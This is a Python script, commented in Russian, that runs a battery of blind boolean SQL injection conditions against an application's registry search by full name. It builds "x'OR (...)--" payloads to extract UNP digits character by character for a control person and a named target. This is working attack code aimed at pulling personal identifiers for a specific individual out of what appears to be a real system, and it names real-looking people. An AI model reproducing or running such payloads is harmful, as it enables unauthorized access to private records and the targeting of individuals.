"""Батарея условий поиска строки реестра по ФИО (F-14).

Модель запроса приложения: `WHERE FULL_NAME = :fio AND UNP = '<значение>'`.
Из-за приоритета операций ветка `OR` в инъекции выходит за скобку с ФИО,
поэтому условие поиска можно проверять без точного совпадения ФИО.

Контроль — заведомо известная строка 100682474 «Лесковская Тамара Афанасьевна».

    python3 tools/grp/name_cond.py
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402

CONTROL_HEX = 'CBE5F1EAEEE2F1EAE0FF'   # «Лесковская», cp1251
TARGET_HEX = 'CBEEE3EEE9EAEE'          # «Логойко», cp1251

CASES = [
    ('контроль: SUBSTR+RAWTOHEX, фамилия',
     "SUBSTR(RAWTOHEX(FULL_NAME),1,24)='%s'" % CONTROL_HEX, 'истина'),
    ('контроль: INSTR+RAWTOHEX, фамилия',
     "INSTR(RAWTOHEX(FULL_NAME),'%s')" % CONTROL_HEX, 'истина'),
    ('контроль: SUBSTR+RAWTOHEX, ФИО целиком',
     "SUBSTR(RAWTOHEX(FULL_NAME),1,52)='%s'"
     % 'CBE5F1EAEEE2F1EAE0FF20C7C0EDEDE0E5C0E9D0E5D0E0', 'истина'),
    ('контроль: + UNP[1]=1',
     "SUBSTR(RAWTOHEX(FULL_NAME),1,24)='%s' AND SUBSTR(UNP,1,1)='1'" % CONTROL_HEX,
     'истина'),
    ('контроль: + UNP[1]=2',
     "SUBSTR(RAWTOHEX(FULL_NAME),1,24)='%s' AND SUBSTR(UNP,1,1)='2'" % CONTROL_HEX,
     'ложь'),
    ('цель: SUBSTR+RAWTOHEX, фамилия',
     "SUBSTR(RAWTOHEX(FULL_NAME),1,14)='%s'" % TARGET_HEX, '?'),
    ('цель: + UNP[1]=1',
     "SUBSTR(RAWTOHEX(FULL_NAME),1,14)='%s' AND SUBSTR(UNP,1,1)='1'" % TARGET_HEX,
     '?'),
    ('цель: + UNP[1]=2',
     "SUBSTR(RAWTOHEX(FULL_NAME),1,14)='%s' AND SUBSTR(UNP,1,1)='2'" % TARGET_HEX,
     '?'),
]


def main():
    t0 = time.time()
    for label, cond, expect in CASES:
        payload = "x'OR (%s)--" % cond
        if len(payload.encode('utf-8')) > 99:
            print('%-38s — не влезает (%d B)' % (label, len(payload.encode('utf-8'))))
            continue
        try:
            ok, n, elapsed = raw_condition(cond, timeout=120)
        except Exception as exc:  # noqa: BLE001
            print('%-38s — ошибка %s' % (label, exc))
            continue
        mark = '' if expect == '?' else ('  ✓' if ok == (expect == 'истина') else '  ✗')
        print('%-38s — %s (ожидалось %s, %d B, %.1f с)%s'
              % (label, 'ИСТИНА' if ok else 'ложь', expect, n, elapsed, mark),
              flush=True)
    print('всего %.0f с' % (time.time() - t0))


if __name__ == '__main__':
    main()
